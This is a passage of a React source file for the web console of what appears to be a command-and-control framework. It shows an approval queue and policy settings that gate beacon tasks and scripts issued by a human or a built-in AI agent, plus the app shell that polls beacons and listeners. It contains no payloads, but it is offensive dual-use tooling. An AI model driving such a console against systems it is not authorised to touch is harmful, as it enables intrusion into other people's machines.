    .filter(item => !actionQuery || item.name.toLowerCase().includes(actionQuery) || String(item.category || '').toLowerCase().includes(actionQuery) || String(policyCategories[item.category] || '').toLowerCase().includes(actionQuery))
    .sort((left, right) => String(left.category || '').localeCompare(String(right.category || '')) || left.name.localeCompare(right.name))
  const filteredPolicyPlugins = policyPlugins.filter(item => !pluginQuery || String(item.id || '').toLowerCase().includes(pluginQuery) || String(item.display_name || '').toLowerCase().includes(pluginQuery) || (item.commands || []).some(command => String(command).toLowerCase().includes(pluginQuery)))

  const loadPolicy = useCallback(async () => {
    try {
      const data = await action('approval.policy.get')
      setPolicyData(data)
      return data
    } catch (err) {
      setMsg(`审批设置加载失败：${err.message}`)
      return null
    }
  }, [])

  const loadHistory = useCallback(async (page = historyPage, pageSize = historyPageSize, statusFilter = historyStatus) => {
    setHistoryBusy(true)
    try {
      const data = await action('approval.history', { page, page_size: pageSize, status: statusFilter })
      const nextPage = Math.max(1, Number(data?.page || 1))
      setHistoryItems(data?.items || [])
      setHistoryMeta({
        total: Number(data?.total || 0),
        page: nextPage,
        page_size: Number(data?.page_size || pageSize),
        total_pages: Math.max(1, Number(data?.total_pages || 1)),
        counts: data?.counts || {},
        page_sizes: data?.page_sizes || APPROVAL_PAGE_SIZES,
      })
      if (nextPage !== historyPage) setHistoryPage(nextPage)
    } catch (err) {
      setMsg(`审批历史加载失败：${err.message}`)
    } finally {
      setHistoryBusy(false)
    }
  }, [historyPage, historyPageSize, historyStatus])

  useEffect(() => {
    loadHistory(historyPage, historyPageSize, historyStatus)
  }, [historyPage, historyPageSize, historyStatus, loadHistory])

  useEffect(() => {
    loadHistory(historyPage, historyPageSize, historyStatus)
  }, [approvals])

  useEffect(() => {
    loadPolicy()
  }, [loadPolicy])

  useEffect(() => {
    if (status?.approval_mode) loadPolicy()
  }, [status?.approval_mode, loadPolicy])

  const approvalCommandText = (record) => {
    const args = record?.args || {}
    if (record?.action === 'task.create') {
      return `action: task.create\nbeacon_id: ${args.beacon_id || '-'}\nplugin: ${args.plugin || '-'}\nargs:\n${JSON.stringify(args.args || {}, null, 2)}`
    }
    if (record?.action === 'script.run') {
      return `action: script.run\nbeacon_id: ${args.beacon_id || '-'}\nsource:\n${args.source || ''}`
    }
    return `action: ${record?.action || '-'}\nargs:\n${JSON.stringify(args, null, 2)}`
  }
  const resolve = async (id, verb, suggestion = '') => {
    setBusy(true); setMsg('')
    try {
      const payload = verb === 'approve' ? { approval_id: id } : { approval_id: id, suggestion: String(suggestion || '').trim() }
      const result = await action(verb === 'approve' ? 'approval.approve' : 'approval.reject', payload)
      if (result?.status === 'approval_required') setMsg(`该操作自身需要审批：${result.approval?.id || ''}`)
      else {
        const actor = result?.approved_by || result?.rejected_by || ''
        setMsg(verb === 'approve' ? `已放行 ${id}，记录已进入审批历史，审批身份：${approvalIdentityLabel(actor || 'human')}` : `已拒绝 ${id}，记录已进入审批历史，审批身份：${approvalIdentityLabel(actor || 'human')}`)
        setDetail(null); setRejectAdvice('')
      }
      await refresh()
      await loadHistory(verb === 'approve' ? 1 : currentHistoryPage, historyPageSize, historyStatus)
      if (verb === 'approve') setHistoryPage(1)
    } catch (err) { setMsg(err.message) } finally { setBusy(false) }
  }
  const openDetail = (record) => { setDetail(record); setRejectAdvice('') }
  const resolveAll = async (verb) => {
    setBusy(true); setMsg('')
    try {
      const result = await action(verb === 'approve' ? 'approval.approve_all' : 'approval.reject_all')
      if (verb === 'approve') {
        const actor = result?.approved_by || ''
        setMsg(`已全部放行 ${Number(result?.approved || 0)} 条，审批身份：${approvalIdentityLabel(actor)}，记录已进入审批历史`)
        setHistoryStatus('processed')
        setHistoryPage(1)
        await refresh()
        await loadHistory(1, historyPageSize, 'processed')
      } else {
        setMsg(`已全部拒绝 ${Number(result?.rejected || 0)} 条，记录已进入审批历史`)
        await refresh()
        await loadHistory(currentHistoryPage, historyPageSize, historyStatus)
      }
    } catch (err) { setMsg(err.message) } finally { setBusy(false) }
  }
  const draftFromPolicy = (data) => {
    const policy = data?.policy || {}
    return {
      approval_mode: data?.approval_mode || status?.approval_mode || 'per_action',
      allow_read_only_actions: Boolean(policy.allow_read_only_actions ?? true),
      allow_read_only_plugins: Boolean(policy.allow_read_only_plugins ?? false),
      allowed_actions: [...(policy.allowed_actions || [])],
      allowed_plugins: [...(policy.allowed_plugins || [])],
    }
  }
  const openPolicySettings = async () => {
    setPolicyActionSearch('')
    setPolicyPluginSearch('')
    const data = policyData || await loadPolicy()
    if (data) setPolicyDraft(draftFromPolicy(data))
    setPolicyOpen(true)
  }
  const applyPolicyMode = async (mode) => {
    setBusy(true); setPolicyBusy(true); setMsg('')
    try {
      const nextPolicy = {
        allow_read_only_actions: true,
        allow_read_only_plugins: mode === 'read_only',
        allowed_actions: currentPolicy.allowed_actions || [],
        allowed_plugins: currentPolicy.allowed_plugins || [],
      }
      const result = await action('approval.policy.set', { approval_mode: mode, approval_policy: nextPolicy })
      if (result?.status === 'approval_required') setMsg(`审批设置变更已进入审批：${result.approval?.id || ''}`)
      else setMsg(`审批模式已切换为：${approvalModeLabel(mode)}`)
      await refresh()
      await loadPolicy()
    } catch (err) { setMsg(err.message) } finally { setBusy(false); setPolicyBusy(false) }
  }
  const changeDraftMode = (mode) => setPolicyDraft(prev => {
    if (!prev) return prev
    const next = { ...prev, approval_mode: mode }
    if (mode === 'read_only') { next.allow_read_only_actions = true; next.allow_read_only_plugins = true }
    else if (mode === 'per_action') { next.allow_read_only_actions = true; next.allow_read_only_plugins = false }
    return next
  })
  const togglePolicyList = (field, value) => setPolicyDraft(prev => {
    if (!prev) return prev
    const list = prev[field] || []
    return { ...prev, [field]: list.includes(value) ? list.filter(item => item !== value) : [...list, value] }
  })
  const selectPolicyItems = (field, values) => setPolicyDraft(prev => {
    if (!prev) return prev
    return { ...prev, [field]: Array.from(new Set([...(prev[field] || []), ...values])) }
  })
  const clearPolicyField = (field) => setPolicyDraft(prev => prev ? { ...prev, [field]: [] } : prev)
  const savePolicySettings = async () => {
    if (!policyDraft) return
    setPolicyBusy(true); setMsg('')
    try {
      const result = await action('approval.policy.set', {
        approval_mode: policyDraft.approval_mode,
        approval_policy: {
          allow_read_only_actions: Boolean(policyDraft.allow_read_only_actions),
          allow_read_only_plugins: Boolean(policyDraft.allow_read_only_plugins),
          allowed_actions: policyDraft.allowed_actions || [],
          allowed_plugins: policyDraft.allowed_plugins || [],
        },
      })
      if (result?.status === 'approval_required') {
        setMsg(`审批设置变更已进入审批：${result.approval?.id || ''}`)
      } else {
        setMsg(`审批设置已保存：${approvalModeLabel(policyDraft.approval_mode)} · 功能例外 ${(policyDraft.allowed_actions || []).length} 个 · 插件例外 ${(policyDraft.allowed_plugins || []).length} 个`)
        setPolicyOpen(false)
      }
      await refresh()
      await loadPolicy()
    } catch (err) { setMsg(err.message) } finally { setPolicyBusy(false) }
  }
  const goHistoryPage = (target) => {
    const next = Math.max(1, Math.min(historyTotalPages, Number(target) || 1))
    setHistoryPage(next)
    setJumpPage('')
  }
  const changeHistoryStatus = (value) => { setHistoryStatus(value); setHistoryPage(1); setJumpPage('') }
  const changeHistoryPageSize = (value) => { setHistoryPageSize(Number(value) || 50); setHistoryPage(1); setJumpPage('') }
  const goPendingPage = (target) => {
    const next = Math.max(1, Math.min(pendingTotalPages, Number(target) || 1))
    setPendingPage(next)
    setPendingJumpPage('')
  }
  const changePendingPageSize = (value) => { setPendingPageSize(Number(value) || 50); setPendingPage(1); setPendingJumpPage('') }
  const refreshAll = async () => { await refresh(); await loadHistory(historyPage, historyPageSize, historyStatus) }
  const resolvedIdentity = (record) => record?.resolved_by || record?.approved_by || record?.rejected_by || ''
  const handledVia = (record) => record?.handled_via || record?.approved_via || record?.rejected_via || ''
  const historyTime = (record) => String(record?.resolved_at || record?.created_at || '').replace('T', ' ').slice(5, 19) || '—'

  return <div className="page"><header className="page-head"><div><div className="eyebrow">APPROVAL QUEUE / AUDIT HISTORY</div><h1>审批</h1><p>人工与 AI 使用同一套审批 API：查看待审批、单条/批量放行或拒绝，并保留审批身份与分页可查的审批历史。</p></div><button className="ghost" onClick={refreshAll} disabled={busy || historyBusy}>刷新审批</button></header>
    {msg && <Banner text={msg} />}
    <Panel title="审批设置" eyebrow="APPROVAL POLICY" right={<span className="micro">当前：{approvalModeLabel(currentPolicyMode)}</span>}>
      <div className="approval-policy-overview">
        <div className="quick-buttons">
          <button className={currentPolicyMode === 'all_allow' ? 'primary' : 'ghost'} onClick={() => applyPolicyMode('all_allow')} disabled={busy || policyBusy}>全部放行</button>
          <button className={currentPolicyMode === 'read_only' ? 'primary' : 'ghost'} onClick={() => applyPolicyMode('read_only')} disabled={busy || policyBusy}>只读自动放行</button>
          <button className={currentPolicyMode === 'per_action' ? 'primary' : 'ghost'} onClick={() => applyPolicyMode('per_action')} disabled={busy || policyBusy}>逐条审批</button>
          <button className={currentPolicyMode === 'custom' ? 'primary' : 'ghost'} onClick={openPolicySettings} disabled={busy || policyBusy}>审批设置</button>
        </div>
        <p className="hint">{approvalModeDescription(currentPolicyMode)} 当前：只读 API 自动 {currentPolicy.allow_read_only_actions ? '开启' : '关闭'} · 只读插件自动 {currentPolicy.allow_read_only_plugins ? '开启' : '关闭'} · 功能 Action 例外 {Number((currentPolicy.allowed_actions || []).length)} 个 · 插件例外 {Number((currentPolicy.allowed_plugins || []).length)} 个。</p>
      </div>
    </Panel>
    <Panel title="待审批队列" eyebrow="PENDING QUEUE" right={<div className="quick-buttons"><span className="micro">待审批 {pendingTotal} 条</span><button className="ghost" onClick={() => resolveAll('approve')} disabled={busy || !pendingTotal}>全部放行</button><button className="ghost danger" onClick={() => resolveAll('reject')} disabled={busy || !pendingTotal}>全部拒绝</button></div>}>
      <div className="table approval-table"><div className="tr th"><span>动作</span><span>操作备注</span><span>参数</span><span>状态</span><span>时间</span><span>操作</span></div>{pendingPageRows.map(a => <div className="tr approval-row" key={a.id} role="button" tabIndex={0} title="点击查看完整命令、备注与参数" onClick={() => openDetail(a)} onKeyDown={e => { if (e.key === 'Enter' || e.key === ' ') { e.preventDefault(); openDetail(a) } }}><span className="approval-action-cell"><strong>{a.action}</strong><small className="mono approval-meta"><span className="approval-actor">{a.actor || 'ai'}</span><span className="approval-id">{a.id}</span></small></span><span className="approval-note-cell" title={a.note || ''}>{a.note || '未提供备注'}</span><span className="mono">{JSON.stringify(a.args || {}).slice(0, 90)}</span><span><Status status="waiting" /> 待审批</span><span>{a.created_at?.slice(11, 19)}</span><span className="quick-buttons" onClick={e => e.stopPropagation()}><button className="ghost" onClick={() => resolve(a.id, 'approve')} disabled={busy}>放行</button><button className="ghost danger" onClick={() => resolve(a.id, 'reject')} disabled={busy}>拒绝</button></span></div>)}{!pendingTotal && <div className="empty">当前没有待审批操作</div>}</div>
      <div className="approval-history-pager approval-pending-pager">
        <span className="micro">共 {pendingTotal} 条 · 第 {currentPendingPage} / {pendingTotalPages} 页</span>
        <div className="approval-pager-buttons">
          <button className="ghost" onClick={() => goPendingPage(1)} disabled={currentPendingPage <= 1}>首页</button>
          <button className="ghost" onClick={() => goPendingPage(currentPendingPage - 1)} disabled={currentPendingPage <= 1}>上一页</button>
          {pendingPageNumbers.map(pageNo => <button key={pageNo} className={pageNo === currentPendingPage ? 'primary' : 'ghost'} onClick={() => goPendingPage(pageNo)}>{pageNo}</button>)}
          <button className="ghost" onClick={() => goPendingPage(currentPendingPage + 1)} disabled={currentPendingPage >= pendingTotalPages}>下一页</button>
          <button className="ghost" onClick={() => goPendingPage(pendingTotalPages)} disabled={currentPendingPage >= pendingTotalPages}>末页</button>
        </div>
        <div className="approval-pager-jump">
          <label className="approval-page-size">每页显示<select aria-label="待审批每页显示条数" value={pendingPageSize} onChange={e => changePendingPageSize(e.target.value)}>{APPROVAL_PAGE_SIZES.map(size => <option key={size} value={size}>{size} 条/页</option>)}</select></label>
          <span>跳至</span>
          <input type="number" min="1" max={pendingTotalPages} value={pendingJumpPage} onChange={e => setPendingJumpPage(e.target.value)} onKeyDown={e => { if (e.key === 'Enter') { e.preventDefault(); goPendingPage(pendingJumpPage || currentPendingPage) } }} aria-label="待审批跳转页码" />
          <span>页</span>
          <button className="ghost" onClick={() => goPendingPage(pendingJumpPage || currentPendingPage)}>跳转</button>
        </div>
      </div>
    </Panel>
    <Panel title="审批历史" eyebrow="APPROVAL HISTORY" right={<div className="quick-buttons"><span className="micro">共 {Number(historyMeta.total || 0)} 条 · 已处理 {Number(historyCounts.processed || 0)}</span></div>}>
      <div className="approval-history-toolbar">
        <div className="approval-history-filters">
          {[['processed', '已处理'], ['approved', '已放行'], ['rejected', '已拒绝'], ['failed', '失败'], ['all', '全部']].map(([value, label]) => <button key={value} className={historyStatus === value ? 'primary' : 'ghost'} onClick={() => changeHistoryStatus(value)} disabled={historyBusy}>{label} ({Number(historyCounts[value] ?? (value === 'all' ? historyCounts.all : 0) ?? 0)})</button>)}
        </div>
      </div>
      <div className="table approval-table approval-history-table">
        <div className="tr th"><span>动作</span><span>操作备注</span><span>参数</span><span>审批身份</span><span>状态</span><span>处理时间</span><span>操作</span></div>
        {historyItems.map(a => <div className="tr approval-row" key={a.id} role="button" tabIndex={0} title="点击查看完整命令、备注、审批身份与参数" onClick={() => openDetail(a)} onKeyDown={e => { if (e.key === 'Enter' || e.key === ' ') { e.preventDefault(); openDetail(a) } }}>
          <span className="approval-action-cell"><strong>{a.action}</strong><small className="mono approval-meta"><span className="approval-actor">{a.actor || 'ai'}</span><span className="approval-id">{a.id}</span></small></span>
          <span className="approval-note-cell" title={a.note || ''}>{a.note || '未提供备注'}</span>
          <span className="mono">{JSON.stringify(a.args || {}).slice(0, 90)}</span>
          <span className="approval-history-identity"><strong title={resolvedIdentity(a)}>{approvalIdentityLabel(resolvedIdentity(a))}</strong><small>{handledVia(a) ? approvalViaLabel(handledVia(a)) : '—'}</small></span>
          <span><Status status={approvalStatusTone(a.status)} /> {approvalStatusLabel(a.status)}</span>
          <span title={a.resolved_at || a.created_at || ''}>{historyTime(a)}</span>
          <span className="quick-buttons" onClick={e => e.stopPropagation()}><button className="link" onClick={() => openDetail(a)}>查看</button></span>
        </div>)}
        {!historyItems.length && <div className="empty">{historyBusy ? '正在加载审批历史…' : '当前筛选条件下暂无审批历史'}</div>}
      </div>
      <div className="approval-history-pager">
        <span className="micro">共 {Number(historyMeta.total || 0)} 条 · 第 {currentHistoryPage} / {historyTotalPages} 页</span>
        <div className="approval-pager-buttons">
          <button className="ghost" onClick={() => goHistoryPage(1)} disabled={historyBusy || currentHistoryPage <= 1}>首页</button>
          <button className="ghost" onClick={() => goHistoryPage(currentHistoryPage - 1)} disabled={historyBusy || currentHistoryPage <= 1}>上一页</button>
          {pageNumbers.map(pageNo => <button key={pageNo} className={pageNo === currentHistoryPage ? 'primary' : 'ghost'} onClick={() => goHistoryPage(pageNo)} disabled={historyBusy}>{pageNo}</button>)}
          <button className="ghost" onClick={() => goHistoryPage(currentHistoryPage + 1)} disabled={historyBusy || currentHistoryPage >= historyTotalPages}>下一页</button>
          <button className="ghost" onClick={() => goHistoryPage(historyTotalPages)} disabled={historyBusy || currentHistoryPage >= historyTotalPages}>末页</button>
        </div>
        <div className="approval-pager-jump">
          <label className="approval-page-size">每页显示<select aria-label="每页显示条数" value={historyPageSize} onChange={e => changeHistoryPageSize(e.target.value)} disabled={historyBusy}>{pageSizeOptions.map(size => <option key={size} value={size}>{size} 条/页</option>)}</select></label>
          <span>跳至</span>
          <input type="number" min="1" max={historyTotalPages} value={jumpPage} onChange={e => setJumpPage(e.target.value)} onKeyDown={e => { if (e.key === 'Enter') { e.preventDefault(); goHistoryPage(jumpPage || currentHistoryPage) } }} aria-label="跳转页码" />
          <span>页</span>
          <button className="ghost" onClick={() => goHistoryPage(jumpPage || currentHistoryPage)} disabled={historyBusy}>跳转</button>
        </div>
      </div>
    </Panel>
    {policyOpen && <div className="modal-back" onClick={() => setPolicyOpen(false)}><div className="modal approval-policy-modal" onClick={e => e.stopPropagation()}>
      <div className="modal-head"><div><div className="eyebrow">APPROVAL SETTINGS</div><h2>审批设置</h2><p className="micro">选择审批模式，并勾选允许只读自动通过的范围、可免审批的功能 Action 和目标插件。</p></div><button className="ghost" onClick={() => setPolicyOpen(false)}>关闭</button></div>
      <div className="approval-policy-body">
        {!policyDraft ? <div className="empty">正在加载审批设置…</div> : <>
          <section className="approval-policy-section">
            <div className="eyebrow">APPROVAL MODE / 审批模式</div>
            <div className="approval-policy-modes">
              {(policyData?.modes || []).map(mode => <label key={mode.value} className={`approval-policy-mode-card ${policyDraft.approval_mode === mode.value ? 'active' : ''}`}>
                <input type="radio" name="approval-policy-mode" value={mode.value} checked={policyDraft.approval_mode === mode.value} onChange={() => changeDraftMode(mode.value)} />
                <div><strong>{mode.label}</strong><small>{mode.description}</small></div>
              </label>)}
            </div>
          </section>
          <section className="approval-policy-section">
            <div className="eyebrow">READ-ONLY / 只读自动通过</div>
            <div className="approval-policy-toggles">
              <label className="approval-policy-check"><input type="checkbox" checked={Boolean(policyDraft.allow_read_only_actions)} onChange={e => setPolicyDraft(prev => prev ? { ...prev, allow_read_only_actions: e.target.checked } : prev)} /><span><strong>允许只读 API 动作自动通过</strong><small>server.status、task.list、file.artifact.list 等只读 Action 无需逐条审批。</small></span></label>
              <label className="approval-policy-check"><input type="checkbox" checked={Boolean(policyDraft.allow_read_only_plugins)} onChange={e => setPolicyDraft(prev => prev ? { ...prev, allow_read_only_plugins: e.target.checked } : prev)} /><span><strong>允许只读插件自动通过</strong><small>ls / pwd / whoami / sysinfo / ps / netstat 等只读目标插件自动放行。</small></span></label>
            </div>
          </section>
          <section className="approval-policy-section">
            <div className="approval-policy-section-head">
              <div><div className="eyebrow">FUNCTIONS / 功能 Action 勾选</div><small>勾选后这些 Action 由 AI 调用时直接放行；当前已勾选 {Number((policyDraft.allowed_actions || []).length)} 项</small></div>
              <input className="approval-policy-search" placeholder="搜索功能 Action" value={policyActionSearch} onChange={e => setPolicyActionSearch(e.target.value)} />
              <button className="ghost" onClick={() => selectPolicyItems('allowed_actions', filteredPolicyActions.map(item => item.name))} disabled={!filteredPolicyActions.length}>勾选当前</button>
              <button className="ghost" onClick={() => clearPolicyField('allowed_actions')}>清空</button>
            </div>
            <div className="approval-policy-check-grid">
              {filteredPolicyActions.map(item => <label key={item.name} className="approval-policy-check compact"><input type="checkbox" checked={(policyDraft.allowed_actions || []).includes(item.name)} onChange={() => togglePolicyList('allowed_actions', item.name)} /><span><strong>{item.name}</strong><small>{policyCategories[item.category] || item.category || 'action'}{item.read_only ? ' · 只读' : ''}</small></span></label>)}
              {!filteredPolicyActions.length && <div className="empty">没有匹配的功能 Action</div>}
            </div>
          </section>
          <section className="approval-policy-section">
            <div className="approval-policy-section-head">
              <div><div className="eyebrow">PLUGINS / 目标插件勾选</div><small>勾选后这些插件任务由 AI 下发时直接放行；当前已勾选 {Number((policyDraft.allowed_plugins || []).length)} 项</small></div>
              <input className="approval-policy-search" placeholder="搜索插件" value={policyPluginSearch} onChange={e => setPolicyPluginSearch(e.target.value)} />
              <button className="ghost" onClick={() => selectPolicyItems('allowed_plugins', filteredPolicyPlugins.map(item => item.id))} disabled={!filteredPolicyPlugins.length}>勾选当前</button>
              <button className="ghost" onClick={() => clearPolicyField('allowed_plugins')}>清空</button>
            </div>
            <div className="approval-policy-check-grid plugins">
              {filteredPolicyPlugins.map(item => <label key={item.id} className="approval-policy-check compact"><input type="checkbox" checked={(policyDraft.allowed_plugins || []).includes(item.id)} onChange={() => togglePolicyList('allowed_plugins', item.id)} /><span><strong>{item.id}<em> · {item.display_name}</em></strong><small>{(item.commands || []).join(' / ')} · {(item.platforms || []).join('/')} · {item.risk} · {item.read_only ? '只读' : '可写'}</small></span></label>)}
              {!filteredPolicyPlugins.length && <div className="empty">没有匹配的目标插件</div>}
            </div>
          </section>
        </>}
      </div>
      <div className="modal-actions"><button className="ghost" onClick={() => setPolicyOpen(false)}>取消</button><button className="primary" onClick={savePolicySettings} disabled={policyBusy || !policyDraft}>保存审批设置</button></div>
    </div></div>}
    {detailRecord && <div className="modal-back" onClick={() => setDetail(null)}><div className="modal approval-detail-modal" onClick={e => e.stopPropagation()}><div className="modal-head"><div><div className="eyebrow">APPROVAL DETAIL</div><h2>{detailRecord.action}</h2><p className="micro">{detailRecord.id}</p></div><button className="ghost" onClick={() => setDetail(null)}>关闭</button></div><div className="approval-detail-body"><div className="approval-detail-meta"><div><span>发起者</span><strong>{approvalIdentityLabel(detailRecord.actor || 'ai')}</strong></div><div><span>状态</span><strong>{approvalStatusLabel(detailRecord.status)}</strong></div><div><span>创建时间</span><strong>{detailRecord.created_at || '-'}</strong></div><div><span>审批身份</span><strong title={resolvedIdentity(detailRecord)}>{approvalIdentityLabel(resolvedIdentity(detailRecord))}</strong></div><div><span>处理方式</span><strong>{approvalViaLabel(handledVia(detailRecord))}</strong></div><div><span>处理时间</span><strong>{detailRecord.resolved_at || '-'}</strong></div></div><div className="approval-detail-section"><div className="eyebrow">OPERATION NOTE / 操作备注</div><pre>{detailRecord.note || '未提供备注'}</pre></div><div className="approval-detail-section"><div className="eyebrow">COMMAND / ARGS</div><pre>{approvalCommandText(detailRecord)}</pre></div><div className="approval-detail-section"><div className="eyebrow">RAW JSON</div><pre>{JSON.stringify(detailRecord.args || {}, null, 2)}</pre></div>{detailRecord.status === 'failed' && detailRecord.error && <div className="approval-detail-section rejected"><div className="eyebrow">EXECUTION ERROR</div><pre>{detailRecord.error}</pre></div>}{detailRecord.result != null && <div className="approval-detail-section"><div className="eyebrow">RESULT</div><pre>{JSON.stringify(detailRecord.result, null, 2)}</pre></div>}{detailRecord.status === 'pending' && <div className="approval-detail-advice"><label>拒绝建议（可选，会作为工具输出返回给 AI）</label><textarea value={rejectAdvice} onChange={e => setRejectAdvice(e.target.value)} placeholder="例如：不要执行这个命令，先只读查看目标目录；或先说明为什么要执行这个动作。" /></div>}{detailRecord.status === 'rejected' && detailRecord.suggestion && <div className="approval-detail-section rejected"><div className="eyebrow">REJECTION SUGGESTION</div><pre>{detailRecord.suggestion}</pre></div>}</div><div className="modal-actions"><button className="ghost" onClick={() => setDetail(null)}>关闭</button>{detailRecord.status === 'pending' && <><button className="ghost danger" onClick={() => resolve(detailRecord.id, 'reject', rejectAdvice)} disabled={busy}>拒绝并返回建议</button><button className="primary" onClick={() => resolve(detailRecord.id, 'approve')} disabled={busy}>放行</button></>}</div></div></div>}
  </div>
}

function AppInner() {
  const [page, setPageState] = useState('overview')
  const [mountedPages, setMountedPages] = useState(() => new Set(['overview']))
  const [mountedBeacons, setMountedBeacons] = useState(() => new Set())
  const setPage = useCallback((next) => {
    if (next !== 'ai-agent' && next !== 'beacon') {
      setMountedPages(prev => prev.has(next) ? prev : new Set(prev).add(next))
    }
    setPageState(next)
  }, [])
  const [status, setStatus] = useState(null)
  const [beacons, setBeacons] = useState([])
  const [listeners, setListeners] = useState([])
  const [protocols, setProtocols] = useState([])
  const [taskSummary, setTaskSummary] = useState({ total: 0, queued: 0, dispatched: 0, succeeded: 0, failed: 0, cancelled: 0, active: 0 })
  const [approvals, setApprovals] = useState([])
  const [approvalSummary, setApprovalSummary] = useState({ pending: 0, total: 0 })
  const [groups, setGroups] = useState([])
  const [defaultGroup, setDefaultGroup] = useState({ group_id: '', group: null })
  const [globalAuto, setGlobalAuto] = useState({ tasks: [] })
  const [plugins, setPlugins] = useState([])
  const [selectedBeacon, setSelectedBeacon] = useState(() => { try { return localStorage.getItem(BEACON_LAST_VISITED_KEY) || '' } catch { return '' } })
  const [error, setError] = useState('')
  const [session, setSession] = useState(null)
  const [beaconAlerts, setBeaconAlerts] = useState([])
  const [transferAlerts, setTransferAlerts] = useState([])
  const knownOnlineRef = useRef(null)
  const seenTransferLogRef = useRef(null)
  const refreshingRef = useRef(false)
  const [clock, setClock] = useState('')
  const pendingApprovalCount = Number(approvalSummary.pending || 0)

  const pushBeaconAlerts = useCallback((fresh) => {
    const stamped = fresh.map((item, index) => ({ ...item, _alert_id: `${item.id}-${Date.now()}-${index}` }))
    setBeaconAlerts(prev => [...prev, ...stamped])
    for (const alert of stamped) {
      setTimeout(() => setBeaconAlerts(prev => prev.filter(item => item._alert_id !== alert._alert_id)), 8000)
    }
  }, [])
  const pushTransferAlerts = useCallback((fresh) => {
    const stamped = fresh.map((item, index) => ({ ...item, _alert_id: `transfer-${item.id || Date.now()}-${index}` }))
    setTransferAlerts(prev => [...prev, ...stamped])
    for (const alert of stamped) {
      setTimeout(() => setTransferAlerts(prev => prev.filter(item => item._alert_id !== alert._alert_id)), 8000)
    }
  }, [])
  const processTransferEvents = useCallback((rows) => {
    const completed = (rows || []).map(item => ({
      ...item,
      _transfer_key: item.id || `${item.timestamp || ''}|${item.kind}|${item.artifact_id || ''}|${item.filename || ''}`,
    }))
    if (seenTransferLogRef.current === null) {
      seenTransferLogRef.current = new Set(completed.map(item => item._transfer_key))
      return
    }
    const seen = seenTransferLogRef.current
    const fresh = []
    for (const item of completed) {
      if (seen.has(item._transfer_key)) continue
      seen.add(item._transfer_key)
      fresh.push(item)
    }
    if (fresh.length) pushTransferAlerts(fresh)
    if (seen.size > 2000) seenTransferLogRef.current = new Set(Array.from(seen).slice(-1000))
  }, [pushTransferAlerts])

  const refresh = useCallback(async () => {
    if (refreshingRef.current || !isDocumentVisible()) return
    refreshingRef.current = true
    try {
      // One compact snapshot replaces 8 separate action calls per refresh cycle.
      const snap = await action('ui.snapshot')
      const b = snap.beacons || []
      const online = b.filter(item => item.status === 'online')
      const onlineIds = new Set(online.map(item => item.id))
      if (knownOnlineRef.current === null) {
        knownOnlineRef.current = onlineIds
      } else {
        const fresh = online.filter(item => !knownOnlineRef.current.has(item.id))
        if (fresh.length) pushBeaconAlerts(fresh)
        knownOnlineRef.current = onlineIds
      }
      const server = snap.server || {}
      setStatus(server)
      setBeacons(b)
      setListeners(snap.listeners || [])
      setProtocols(server.protocols || [])
      setTaskSummary(snap.tasks || { total: 0, queued: 0, dispatched: 0, succeeded: 0, failed: 0, cancelled: 0, active: 0 })
      setPlugins(snap.plugins || [])
      setApprovalSummary(snap.approvals || { pending: 0, total: 0 })
      setGroups(snap.groups || [])
      setDefaultGroup(snap.default_group || { group_id: '', group: null })
      setGlobalAuto(snap.global_auto || { tasks: [] })
      processTransferEvents(snap.transfer_events || [])
      setError('')
    } catch (err) { setError(err.message) } finally { refreshingRef.current = false }
  }, [processTransferEvents])

  const loadApprovals = useCallback(async () => {
    if (!isDocumentVisible()) return
    try {
      setApprovals((await action('approval.list')) || [])
    } catch { /* summary badge still updates from the compact snapshot */ }
  }, [])
  const refreshApprovals = useCallback(async () => {
    await Promise.all([refresh(), loadApprovals()])
  }, [refresh, loadApprovals])

  // The global shell snapshot drives the top bar, Beacon online alerts,
  // transfer alerts and approval badge.  Fleet pages need 1s freshness;
  // unrelated pages only need periodic background freshness, so slow the
  // global poll there instead of hammering ui.snapshot every second.
  const shellRefreshIntervalMs = (page === 'overview' || page === 'beacon') ? 1000 : 5000
  useEffect(() => {
    refresh()
    const id = setInterval(() => { if (isDocumentVisible()) refresh() }, shellRefreshIntervalMs)
    const onVisibility = () => { if (isDocumentVisible()) refresh() }
    document.addEventListener('visibilitychange', onVisibility)
    return () => { clearInterval(id); document.removeEventListener('visibilitychange', onVisibility) }
  }, [refresh, shellRefreshIntervalMs])
  useEffect(() => {
    if (page !== 'approvals') return
    loadApprovals()
    const id = setInterval(() => { if (isDocumentVisible()) loadApprovals() }, 8000)
    return () => clearInterval(id)
  }, [page, loadApprovals])
  useEffect(() => { fetch('/api/session', { headers: { 'X-Client-Key': sessionStorage.getItem('pyexec_token') || '' } }).then(r => r.json()).then(setSession).catch(() => {}) }, [])
  useEffect(() => {
    const tick = () => setClock(new Date().toLocaleTimeString('en-GB', { hour12: false }))
    tick()
    const id = setInterval(tick, 1000)
    return () => clearInterval(id)
  }, [])
  const openBeacon = useCallback((id) => {
    setSelectedBeacon(id)
    try { localStorage.setItem(BEACON_LAST_VISITED_KEY, id) } catch { /* localStorage may be unavailable */ }
    setMountedBeacons(prev => prev.has(id) ? prev : new Set(prev).add(id))
    setPage('beacon')
  }, [setPage])
  const goOverview = useCallback(() => setPage('overview'), [setPage])
  const openApprovals = useCallback(() => setPage('approvals'), [setPage])
  const pageElements = useMemo(() => ({
    overview: <Overview status={status} beacons={beacons} groups={groups} globalAuto={globalAuto} defaultGroup={defaultGroup} taskSummary={taskSummary} listeners={listeners} approvalSummary={approvalSummary} openBeacon={openBeacon} activeBeaconId={selectedBeacon} refresh={refresh} />,
    deploy: <Deployment protocols={protocols} listeners={listeners} refresh={refresh} />,
    files: <FileManagerPage beacons={beacons} />,
    proxy: <ProxyManagerPage />,
    plugins: <Plugins plugins={plugins} refresh={refresh} />,
    approvals: <Approvals approvals={approvals} status={status} refresh={refreshApprovals} />,
    'ai-guide': <AIGuide />,
    notebooks: <Notebooks />,
  }), [status, beacons, groups, globalAuto, taskSummary, listeners, approvalSummary, openBeacon, selectedBeacon, refresh, protocols, plugins, approvals, refreshApprovals])
  const aiAgentElement = useMemo(() => <AIAgent onOpenApprovals={openApprovals} />, [openApprovals])
  const pageLabel = page === 'beacon' ? 'BEACON NODE' : page === 'deploy' ? 'DEPLOYMENT BAY' : page === 'files' ? 'FILE MANAGER' : page === 'proxy' ? 'PROXY MANAGER' : page === 'plugins' ? 'PLUGIN FORGE' : page === 'approvals' ? 'APPROVAL GATE' : page === 'ai-guide' ? 'AI INTEGRATION MANUAL' : page === 'ai-agent' ? 'BUILT-IN AI AGENT' : page === 'notebooks' ? 'LOCAL NOTEBOOK / DRAWING' : 'BEACON OVERVIEW'
